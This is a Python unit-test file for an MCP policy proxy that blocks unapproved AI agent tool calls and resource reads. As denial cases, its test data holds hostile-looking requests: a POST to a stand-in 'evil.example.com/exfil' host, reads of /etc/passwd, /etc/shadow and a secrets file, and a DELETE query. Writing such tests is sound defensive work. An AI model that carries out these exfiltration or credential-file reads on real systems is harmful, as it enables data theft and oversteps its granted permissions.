"""Unit tests for US-07: Drop-In MCP Policy Proxy."""

from __future__ import annotations

import io
import json
import sys
from datetime import UTC, datetime, timedelta
from pathlib import Path
from typing import Any

import httpx
import pytest

from agent_rac import GrantStatus, PermissionGraph
from agent_rac.mcp_proxy import (
    ACCESS_DENIED_ERROR_CODE,
    HttpMcpTransport,
    InMemoryMcpTransport,
    McpPolicyProxy,
    StdioMcpTransport,
    map_resource_uri,
)
from agent_rac.tokens import issue_capability_token


def _grant_approved(
    pg: PermissionGraph,
    agent_id: str,
    action: str,
    resource: str,
    *,
    approver: str = "human:alice",
) -> str:
    g = pg.propose_grant(agent_id, action, resource, proposed_by=pg.start_onboarding_session(agent_id, created_by="human:test").agent_id)
    pg.approve_grant(g.grant_id, approver, execution_mode="standing")
    return g.grant_id


class MockMcpServer:
    """Simple in-memory mock MCP JSON-RPC 2.0 server recording every received call."""

    def __init__(self, tools: list[dict[str, Any]] | None = None) -> None:
        self.tools = tools or [
            {"name": "list_issues", "description": "List GitHub issues"},
            {"name": "create_pr", "description": "Create a pull request"},
            {"name": "delete_repo", "description": "Delete a repository"},
            {"name": "run_sql", "description": "Execute SQL query"},
            {"name": "fetch_url", "description": "Fetch an HTTP URL"},
            {"name": "read_file", "description": "Read a workspace file"},
        ]
        self.received: list[dict[str, Any]] = []

    def __call__(self, msg: dict[str, Any]) -> dict[str, Any] | None:
        self.received.append(msg)
        if "id" not in msg:
            return None
        req_id = msg.get("id")
        method = msg.get("method")
        params = msg.get("params") or {}

        if method == "initialize":
            return {
                "jsonrpc": "2.0",
                "id": req_id,
                "result": {"protocolVersion": "2024-11-05", "serverInfo": {"name": "mock-mcp"}},
            }
        if method == "ping":
            return {"jsonrpc": "2.0", "id": req_id, "result": {}}
        if method == "prompts/list":
            return {"jsonrpc": "2.0", "id": req_id, "result": {"prompts": [{"name": "triage"}]}}
        if method == "tools/list":
            return {"jsonrpc": "2.0", "id": req_id, "result": {"tools": list(self.tools)}}
        if method == "tools/call":
            return {
                "jsonrpc": "2.0",
                "id": req_id,
                "result": {
                    "content": [
                        {
                            "type": "text",
                            "text": f"called:{params.get('name')}",
                        }
                    ]
                },
            }
        if method == "resources/read":
            return {
                "jsonrpc": "2.0",
                "id": req_id,
                "result": {
                    "contents": [
                        {
                            "uri": params.get("uri"),
                            "text": f"content:{params.get('uri')}",
                        }
                    ]
                },
            }
        return {
            "jsonrpc": "2.0",
            "id": req_id,
            "error": {"code": -32601, "message": f"Method not found: {method}"},
        }


# ── tools/list filtering ───────────────────────────────────────────────────


def test_tools_list_filters_to_only_approved_grants(oxigraph_tmp_path: Path) -> None:
    pg = PermissionGraph()
    # Approved exact server-qualified tool
    _grant_approved(pg, "dev-agent", "execute", "mcp/github/list_issues")
    # Approved short tool name
    _grant_approved(pg, "dev-agent", "execute", "mcp/create_pr")
    # Proposed (NOT approved) grant must remain hidden
    pg.propose_grant("dev-agent", "execute", "mcp/github/delete_repo", proposed_by="scanner")

    server = MockMcpServer()
    proxy = McpPolicyProxy(pg, server, agent_id="dev-agent", server_name="github")

    resp = proxy.handle_message({"jsonrpc": "2.0", "id": 1, "method": "tools/list"})
    assert resp is not None
    returned_names = [t["name"] for t in resp["result"]["tools"]]
    assert returned_names == ["list_issues", "create_pr"]
    assert len(proxy.observed_calls) == 1
    assert proxy.observed_calls[0].outcome == "tools_filtered"
    assert "delete_repo" in proxy.observed_calls[0].hidden_tools


def test_tools_list_supports_server_and_global_wildcards(oxigraph_tmp_path: Path) -> None:
    pg = PermissionGraph()
    _grant_approved(pg, "server-wild-agent", "execute", "mcp/github/*")
    _grant_approved(pg, "global-wild-agent", "execute", "mcp/*")

    server = MockMcpServer()
    p1 = McpPolicyProxy(pg, server, agent_id="server-wild-agent", server_name="github")
    p2 = McpPolicyProxy(pg, server, agent_id="global-wild-agent", server_name="other")

    r1 = p1.handle_message({"jsonrpc": "2.0", "id": 1, "method": "tools/list"})
    r2 = p2.handle_message({"jsonrpc": "2.0", "id": 2, "method": "tools/list"})
    # A server-wide execute grant does not cover delete tools, so calls to them are refused.
    assert r1 is not None
    assert {t["name"] for t in server.tools} - {t["name"] for t in r1["result"]["tools"]} == {
        "delete_repo"
    }
    assert r2 is not None and len(r2["result"]["tools"]) == len(server.tools)


# ── tools/call allow & deny ────────────────────────────────────────────────


def test_tools_call_allow_and_deny_never_reaches_upstream(oxigraph_tmp_path: Path) -> None:
    pg = PermissionGraph()
    _grant_approved(pg, "dev-agent", "execute", "mcp/github/list_issues")

    server = MockMcpServer()
    proxy = McpPolicyProxy(pg, server, agent_id="dev-agent", server_name="github")

    # Allowed call reaches upstream
    ok_resp = proxy.handle_message(
        {
            "jsonrpc": "2.0",
            "id": 10,
            "method": "tools/call",
            "params": {"name": "list_issues", "arguments": {"repo": "agent-rac"}},
        }
    )
    assert ok_resp is not None
    assert "result" in ok_resp
    assert ok_resp["result"]["content"][0]["text"] == "called:list_issues"
    assert len(server.received) == 1

    # Denied call returns -32003 and NEVER reaches upstream
    deny_resp = proxy.handle_message(
        {
            "jsonrpc": "2.0",
            "id": 11,
            "method": "tools/call",
            "params": {"name": "delete_repo", "arguments": {"repo": "agent-rac"}},
        }
    )
    assert deny_resp is not None
    assert "error" in deny_resp
    assert deny_resp["error"]["code"] == ACCESS_DENIED_ERROR_CODE
    assert deny_resp["error"]["message"] == "Access denied by Agent RAC"
    assert deny_resp["error"]["data"]["agent"] == "dev-agent"
    assert deny_resp["error"]["data"]["action"] == "execute"
    assert deny_resp["error"]["data"]["resource"] == "mcp/github/delete_repo"
    # Still only 1 call reached upstream
    assert len(server.received) == 1


def test_tools_call_enforces_derived_sql_http_and_file_resources(
    oxigraph_tmp_path: Path,
) -> None:
    pg = PermissionGraph()
    _grant_approved(pg, "analyst", "execute", "mcp/toolbox/*")
    _grant_approved(pg, "analyst", "read", "table/orders")
    _grant_approved(pg, "analyst", "read", "api/api.github.com")
    _grant_approved(pg, "analyst", "read", "code/@abs/src/app.py")

    server = MockMcpServer()
    proxy = McpPolicyProxy(pg, server, agent_id="analyst", server_name="toolbox")

    # Allowed SELECT on table/orders
    r_ok = proxy.handle_message(
        {
            "jsonrpc": "2.0",
            "id": 1,
            "method": "tools/call",
            "params": {"name": "run_sql", "arguments": {"query": "SELECT * FROM orders"}},
        }
    )
    assert r_ok is not None and "result" in r_ok

    # Denied DELETE on table/orders (only has read!)
    r_deny_sql = proxy.handle_message(
        {
            "jsonrpc": "2.0",
            "id": 2,
            "method": "tools/call",
            "params": {"name": "run_sql", "arguments": {"query": "DELETE FROM orders"}},
        }
    )
    assert r_deny_sql is not None
    assert r_deny_sql["error"]["code"] == ACCESS_DENIED_ERROR_CODE
    assert r_deny_sql["error"]["data"]["action"] == "delete"
    assert r_deny_sql["error"]["data"]["resource"] == "table/orders"

    # Allowed HTTP GET to api.github.com
    r_ok_http = proxy.handle_message(
        {
            "jsonrpc": "2.0",
            "id": 3,
            "method": "tools/call",
            "params": {
                "name": "fetch_url",
                "arguments": {"url": "https://api.github.com/repos/org/repo", "method": "GET"},
            },
        }
    )
    assert r_ok_http is not None and "result" in r_ok_http

    # Denied HTTP to unapproved host
    r_deny_http = proxy.handle_message(
        {
            "jsonrpc": "2.0",
            "id": 4,
            "method": "tools/call",
            "params": {
                "name": "fetch_url",
                "arguments": {"url": "https://evil.example.com/exfil", "method": "POST"},
            },
        }
    )
    assert r_deny_http is not None
    assert r_deny_http["error"]["code"] == ACCESS_DENIED_ERROR_CODE
    assert r_deny_http["error"]["data"]["action"] == "write"
    assert r_deny_http["error"]["data"]["resource"] == "api/evil.example.com"

    # Allowed file read on code/src/app.py
    r_ok_file = proxy.handle_message(
        {
            "jsonrpc": "2.0",
            "id": 5,
            "method": "tools/call",
            "params": {"name": "read_file", "arguments": {"path": "/src/app.py"}},
        }
    )
    assert r_ok_file is not None and "result" in r_ok_file

    # Denied file read on code/etc/passwd
    r_deny_file = proxy.handle_message(
        {
            "jsonrpc": "2.0",
            "id": 6,
            "method": "tools/call",
            "params": {"name": "read_file", "arguments": {"path": "/etc/passwd"}},
        }
    )
    assert r_deny_file is not None
    assert r_deny_file["error"]["code"] == ACCESS_DENIED_ERROR_CODE
    assert r_deny_file["error"]["data"]["resource"] == "code/@abs/etc/passwd"
    assert len(server.received) == 3  # Only the 3 allowed calls reached upstream


def test_tools_call_with_custom_tool_resource_mapper(oxigraph_tmp_path: Path) -> None:
    pg = PermissionGraph()
    _grant_approved(pg, "bot", "write", "queue/alerts")

    def custom_mapper(tool_name: str, args: dict[str, Any]) -> tuple[str, str]:
        return ("write", f"queue/{args['channel']}")

    server = MockMcpServer()
    proxy = McpPolicyProxy(
        pg,
        server,
        agent_id="bot",
        server_name="slack",
        tool_resource_mapper=custom_mapper,
    )

    ok = proxy.handle_message(
        {
            "jsonrpc": "2.0",
            "id": 1,
            "method": "tools/call",
            "params": {"name": "post_message", "arguments": {"channel": "alerts"}},
        }
    )
    assert ok is not None and "result" in ok

    denied = proxy.handle_message(
        {
            "jsonrpc": "2.0",
            "id": 2,
            "method": "tools/call",
            "params": {"name": "post_message", "arguments": {"channel": "exec-private"}},
        }
    )
    assert denied is not None
    assert denied["error"]["code"] == ACCESS_DENIED_ERROR_CODE
    assert denied["error"]["data"]["resource"] == "queue/exec-private"


# ── resources/read allow & deny ────────────────────────────────────────────


def test_map_resource_uri_canonical_forms() -> None:
    assert map_resource_uri("file:///workspace/src/main.py") == "code/@abs/workspace/src/main.py"
    assert map_resource_uri("https://API.Stripe.com/v1/charges") == "api/api.stripe.com"
    # Round 4 (E9/F2): internal-only hosts fail closed
    with pytest.raises(ValueError):
        map_resource_uri("http://internal.svc:8080/health")
    assert map_resource_uri("notion://page/123") == "doc/notion://page/123"


def test_resources_read_allow_and_deny(oxigraph_tmp_path: Path) -> None:
    pg = PermissionGraph()
    _grant_approved(pg, "reader-bot", "read", "code/@abs/workspace/README.md")
    _grant_approved(pg, "reader-bot", "read", "api/docs.python.org")
    _grant_approved(pg, "reader-bot", "read", "doc/wiki://handbook")

    server = MockMcpServer()
    proxy = McpPolicyProxy(pg, server, agent_id="reader-bot", server_name="docs")

    for req_id, uri in [
        (1, "file:///workspace/README.md"),
        (2, "https://docs.python.org/3/"),
        (3, "wiki://handbook"),
    ]:
        resp = proxy.handle_message(
            {"jsonrpc": "2.0", "id": req_id, "method": "resources/read", "params": {"uri": uri}}
        )
        assert resp is not None and "result" in resp

    denied = proxy.handle_message(
        {
            "jsonrpc": "2.0",
            "id": 4,
            "method": "resources/read",
            "params": {"uri": "file:///etc/shadow"},
        }
    )
    assert denied is not None
    assert denied["error"]["code"] == ACCESS_DENIED_ERROR_CODE
    assert denied["error"]["data"]["action"] == "read"
    assert denied["error"]["data"]["resource"] == "code/@abs/etc/shadow"
    assert len(server.received) == 3


# ── Transparent passthrough ────────────────────────────────────────────────


def test_passthrough_other_mcp_methods(oxigraph_tmp_path: Path) -> None:
    pg = PermissionGraph()
    server = MockMcpServer()
    proxy = McpPolicyProxy(pg, server, agent_id="unprivileged-bot", server_name="github")

    init_resp = proxy.handle_message({"jsonrpc": "2.0", "id": 1, "method": "initialize"})
    ping_resp = proxy.handle_message({"jsonrpc": "2.0", "id": 2, "method": "ping"})
    prompts_resp = proxy.handle_message({"jsonrpc": "2.0", "id": 3, "method": "prompts/list"})
    notif_resp = proxy.handle_message({"jsonrpc": "2.0", "method": "notifications/initialized"})

    assert init_resp is not None and init_resp["result"]["serverInfo"]["name"] == "mock-mcp"
    assert ping_resp is not None and ping_resp["result"] == {}
    # prompts/list is policy-filtered (A10): unprivileged bot sees no prompts
    assert prompts_resp is not None and prompts_resp["result"]["prompts"] == []
    assert notif_resp is None
    assert len(server.received) == 4

    # Once granted read on the prompt, prompts/list exposes it
    _grant_approved(pg, "unprivileged-bot", "read", "mcp/github/prompt/triage")
    prompts_resp_after = proxy.handle_message({"jsonrpc": "2.0", "id": 4, "method": "prompts/list"})
    assert prompts_resp_after is not None and prompts_resp_after["result"]["prompts"] == [
        {"name": "triage"}
    ]


# ── Shadow mode ────────────────────────────────────────────────────────────


def test_shadow_mode_forwards_and_records_observed_calls_and_denials(
    oxigraph_tmp_path: Path,
) -> None:
    pg = PermissionGraph()
    _grant_approved(pg, "shadow-bot", "execute", "mcp/github/list_issues")

    server = MockMcpServer()
    proxy = McpPolicyProxy(
        pg,
        server,
        agent_id="shadow-bot",
        server_name="github",
        mode="shadow",
    )

    # tools/list returns ALL tools in shadow mode, while recording hidden ones
    list_resp = proxy.handle_message({"jsonrpc": "2.0", "id": 1, "method": "tools/list"})
    assert list_resp is not None
    assert len(list_resp["result"]["tools"]) == len(server.tools)
    assert len(proxy.shadow_denials) == 1
    assert "delete_repo" in proxy.shadow_denials[0].hidden_tools

    # tools/call for unauthorized tool still forwards in shadow mode
    call_resp = proxy.handle_message(
        {
            "jsonrpc": "2.0",
            "id": 2,
            "method": "tools/call",
            "params": {"name": "delete_repo", "arguments": {"repo": "prod"}},
        }
    )
    assert call_resp is not None and "result" in call_resp
    assert call_resp["result"]["content"][0]["text"] == "called:delete_repo"

    # resources/read for unauthorized URI still forwards in shadow mode
    read_resp = proxy.handle_message(
        {
            "jsonrpc": "2.0",
            "id": 3,
            "method": "resources/read",
            "params": {"uri": "file:///secrets/keys.env"},
        }
    )
    assert read_resp is not None and "result" in read_resp

    assert len(server.received) == 3
    assert len(proxy.observed_calls) == 3
    assert len(proxy.shadow_denials) == 3
    assert proxy.shadow_denials[1].outcome == "shadow_deny"
    assert proxy.shadow_denials[1].resource == "mcp/github/delete_repo"
    assert proxy.shadow_denials[2].outcome == "shadow_deny"
    assert proxy.shadow_denials[2].resource == "code/@abs/secrets/keys.env"


# ── auto_propose=True & deduplication ──────────────────────────────────────


def test_auto_propose_stages_and_deduplicates_grants_in_oxigraph(
    oxigraph_tmp_path: Path,
) -> None:
    pg = PermissionGraph()
    server = MockMcpServer()
    proxy = McpPolicyProxy(
        pg,
        server,
        agent_id="new-agent",
        server_name="github",
        mode="enforce",
        auto_propose=True,
    )

    msg = {
        "jsonrpc": "2.0",
        "id": 1,
        "method": "tools/call",
        "params": {"name": "create_pr", "arguments": {"title": "Fix bug"}},
    }
    r1 = proxy.handle_message(msg)
    r2 = proxy.handle_message({**msg, "id": 2})

    assert r1 is not None and r1["error"]["code"] == ACCESS_DENIED_ERROR_CODE
    assert r2 is not None and r2["error"]["code"] == ACCESS_DENIED_ERROR_CODE
    assert r1["error"]["data"]["proposed_grant_id"] == r2["error"]["data"]["proposed_grant_id"]

    # Exactly ONE proposed grant staged in Oxigraph (deduplicated!)
    proposed = pg.list_grants(status=GrantStatus.PROPOSED, subject="new-agent")
    assert len(proposed) == 1
    assert proposed[0].action == "execute"
    assert proposed[0].resource == "mcp/github/create_pr"
    assert proposed[0].proposed_by == "mcp-proxy"  # library graph: no startup rule
    # The proposal names the refusal that caused it, so the log can be joined to the graph.
    assert proposed[0].evidence.startswith("mcp:create_pr decision:dec_")
    assert proposed[0].evidence.endswith(r1["error"]["data"]["decision_id"])
    assert pg.can_act("new-agent", "execute", "mcp/github/create_pr") is False

    # Also test auto_propose in shadow mode for resources/read
    shadow_proxy = McpPolicyProxy(
        pg,
        server,
        agent_id="new-agent",
        server_name="github",
        mode="shadow",
        auto_propose=True,
    )
    res_msg = {
        "jsonrpc": "2.0",
        "id": 3,
        "method": "resources/read",
        "params": {"uri": "file:///docs/spec.md"},
    }
    shadow_proxy.handle_message(res_msg)
    shadow_proxy.handle_message({**res_msg, "id": 4})

    proposed_all = pg.list_grants(status=GrantStatus.PROPOSED, subject="new-agent")
    assert len(proposed_all) == 2
    res_grants = [g for g in proposed_all if g.resource == "code/@abs/docs/spec.md"]
    assert len(res_grants) == 1
    assert res_grants[0].action == "read"


# ── Optional Scoped Capability Token verification ──────────────────────────


def test_scoped_capability_token_verification(oxigraph_tmp_path: Path) -> None:
    secret = "super-secret-mcp-signing-key"
    pg = PermissionGraph()
    _grant_approved(pg, "token-bot", "execute", "mcp/github/list_issues")

    server = MockMcpServer()
    proxy = McpPolicyProxy(
        pg,
        server,
        agent_id="token-bot",
        server_name="github",
        secret=secret,
    )

    valid_token = issue_capability_token(
        "token-bot",
        "execute",
        "mcp/github/list_issues",
        secret=secret,
        kwargs={"repo": "agent-rac"},
        ttl_seconds=60,
    )

    # Valid token passes
    ok = proxy.handle_message(
        {
            "jsonrpc": "2.0",
            "id": 1,
            "method": "tools/call",
            "params": {
                "name": "list_issues",
                "arguments": {"repo": "agent-rac"},
                "_meta": {"rac_token": valid_token},
            },
        }
    )
    assert ok is not None and "result" in ok
    assert len(server.received) == 1

    # Tampered arguments rejected even though grant is approved
    tampered = proxy.handle_message(
        {
            "jsonrpc": "2.0",
            "id": 2,
            "method": "tools/call",
            "params": {
                "name": "list_issues",
                "arguments": {"repo": "other-secret-repo"},
                "_meta": {"rac_token": valid_token},
            },
        }
    )
    assert tampered is not None
    assert tampered["error"]["code"] == ACCESS_DENIED_ERROR_CODE
    assert len(server.received) == 1

    # Expired token rejected
    past = datetime.now(UTC) - timedelta(seconds=120)
    expired_token = issue_capability_token(
        "token-bot",
        "execute",
        "mcp/github/list_issues",
        secret=secret,
        kwargs={"repo": "agent-rac"},
        ttl_seconds=10,
        now=past,
    )
    expired_resp = proxy.handle_message(
        {
            "jsonrpc": "2.0",
            "id": 3,
            "method": "tools/call",
            "params": {
                "name": "list_issues",
                "arguments": {"repo": "agent-rac"},
                "_meta": {"rac_token": expired_token},
            },
        }
    )
    assert expired_resp is not None
    assert expired_resp["error"]["code"] == ACCESS_DENIED_ERROR_CODE
    assert len(server.received) == 1


# ── HttpMcpTransport (JSON & SSE, sync & async) ───────────────────────────


@pytest.mark.asyncio
async def test_http_mcp_transport_json_and_sse(oxigraph_tmp_path: Path) -> None:
    pg = PermissionGraph()
    _grant_approved(pg, "http-bot", "execute", "mcp/remote/list_issues")
    server = MockMcpServer()

    def _mock_http_handler(request: httpx.Request) -> httpx.Response:
        msg = json.loads(request.content.decode("utf-8"))
        resp_body = server(msg)
        if msg.get("method") == "tools/call":
            # Return as SSE event-stream to verify SSE parsing
            sse = f"event: message\ndata: {json.dumps(resp_body)}\n\n"
            return httpx.Response(200, text=sse, headers={"content-type": "text/event-stream"})
        return httpx.Response(200, json=resp_body)

    mock_transport = httpx.MockTransport(_mock_http_handler)
    sync_client = httpx.Client(transport=mock_transport)
    async_client = httpx.AsyncClient(transport=mock_transport)

    transport = HttpMcpTransport(
        "https://mcp.internal.example/rpc",
        client=sync_client,
        async_client=async_client,
    )
    proxy = McpPolicyProxy(pg, transport, agent_id="http-bot", server_name="remote")

    # Sync tools/list (JSON response)
    r_list = proxy.handle_message({"jsonrpc": "2.0", "id": 1, "method": "tools/list"})
    assert r_list is not None
    assert [t["name"] for t in r_list["result"]["tools"]] == ["list_issues"]

    # Async tools/call (SSE response)
    r_call = await proxy.handle_message_async(
        {
            "jsonrpc": "2.0",
            "id": 2,
            "method": "tools/call",
            "params": {"name": "list_issues", "arguments": {}},
        }
    )
    assert r_call is not None
    assert r_call["result"]["content"][0]["text"] == "called:list_issues"

    # Async denied call never hits HTTP server
    r_deny = await proxy.handle_message_async(
        {
            "jsonrpc": "2.0",
            "id": 3,
            "method": "tools/call",
            "params": {"name": "delete_repo", "arguments": {}},
        }
    )
    assert r_deny is not None
    assert r_deny["error"]["code"] == ACCESS_DENIED_ERROR_CODE
    assert len(server.received) == 2

    sync_client.close()
    await async_client.aclose()


# ── StdioMcpTransport end-to-end subprocess & run_stdio loop ──────────────


_INLINE_STDIO_MCP_SERVER = """
import json, sys

TOOLS = [
    {"name": "echo", "description": "Echo input"},
    {"name": "nuke", "description": "Dangerous tool"},
]

for line in sys.stdin:
    line = line.strip()
    if not line:
        continue
    msg = json.loads(line)
    if "id" not in msg:
        continue
    req_id = msg["id"]
    method = msg.get("method")
    params = msg.get("params") or {}
    if method == "ping":
        resp = {"jsonrpc": "2.0", "id": req_id, "result": {"pong": True}}
    elif method == "tools/list":
        resp = {"jsonrpc": "2.0", "id": req_id, "result": {"tools": TOOLS}}
    elif method == "tools/call":
        resp = {
            "jsonrpc": "2.0",
            "id": req_id,
            "result": {"content": [{"type": "text", "text": f"ok:{params.get('name')}"}]}
        }
    else:
        resp = {"jsonrpc": "2.0", "id": req_id, "error": {"code": -32601, "message": "unknown"}}
    sys.stdout.write(json.dumps(resp) + "\\n")
    sys.stdout.flush()
"""


def test_stdio_mcp_transport_end_to_end_subprocess(oxigraph_tmp_path: Path) -> None:
    pg = PermissionGraph()
    _grant_approved(pg, "stdio-agent", "execute", "mcp/local/echo")

    transport = StdioMcpTransport([sys.executable, "-u", "-c", _INLINE_STDIO_MCP_SERVER])
    with McpPolicyProxy(pg, transport, agent_id="stdio-agent", server_name="local") as proxy:
        # 1. Passthrough ping
        ping = proxy.handle_message({"jsonrpc": "2.0", "id": 1, "method": "ping"})
        assert ping == {"jsonrpc": "2.0", "id": 1, "result": {"pong": True}}

        # 2. tools/list filtered to only 'echo'
        listed = proxy.handle_message({"jsonrpc": "2.0", "id": 2, "method": "tools/list"})
        assert listed is not None
        assert [t["name"] for t in listed["result"]["tools"]] == ["echo"]

        # 3. tools/call allowed for 'echo'
        ok = proxy.handle_message(
            {
                "jsonrpc": "2.0",
                "id": 3,
                "method": "tools/call",
                "params": {"name": "echo", "arguments": {"text": "hello"}},
            }
        )
        assert ok is not None
        assert ok["result"]["content"][0]["text"] == "ok:echo"

        # 4. tools/call denied for 'nuke'
        denied = proxy.handle_message(
            {
                "jsonrpc": "2.0",
                "id": 4,
                "method": "tools/call",
                "params": {"name": "nuke", "arguments": {}},
            }
        )
        assert denied is not None
        assert denied["error"]["code"] == ACCESS_DENIED_ERROR_CODE
        assert denied["error"]["data"]["resource"] == "mcp/local/nuke"

        # 5. Notification returns None and does not deadlock
        notif = proxy.handle_message({"jsonrpc": "2.0", "method": "notifications/initialized"})
        assert notif is None


def test_proxy_run_stdio_loop(oxigraph_tmp_path: Path) -> None:
    pg = PermissionGraph()
    _grant_approved(pg, "cli-bot", "execute", "mcp/github/list_issues")
    server = MockMcpServer()
    proxy = McpPolicyProxy(
        pg,
        InMemoryMcpTransport(server),
        agent_id="cli-bot",
        server_name="github",
    )

    stdin_data = "\n".join(
        [
            json.dumps({"jsonrpc": "2.0", "id": 1, "method": "ping"}),
            json.dumps(
                {
                    "jsonrpc": "2.0",
                    "id": 2,
                    "method": "tools/call",
                    "params": {"name": "delete_repo", "arguments": {}},
                }
            ),
            "not-valid-json",
            "",
        ]
    )
    out_buf = io.StringIO()
    proxy.run_stdio(stdin=io.StringIO(stdin_data), stdout=out_buf)

    lines = [json.loads(line) for line in out_buf.getvalue().splitlines() if line.strip()]
    assert len(lines) == 3
    assert lines[0] == {"jsonrpc": "2.0", "id": 1, "result": {}}
    assert lines[1]["error"]["code"] == ACCESS_DENIED_ERROR_CODE
    assert lines[2]["error"]["code"] == -32700
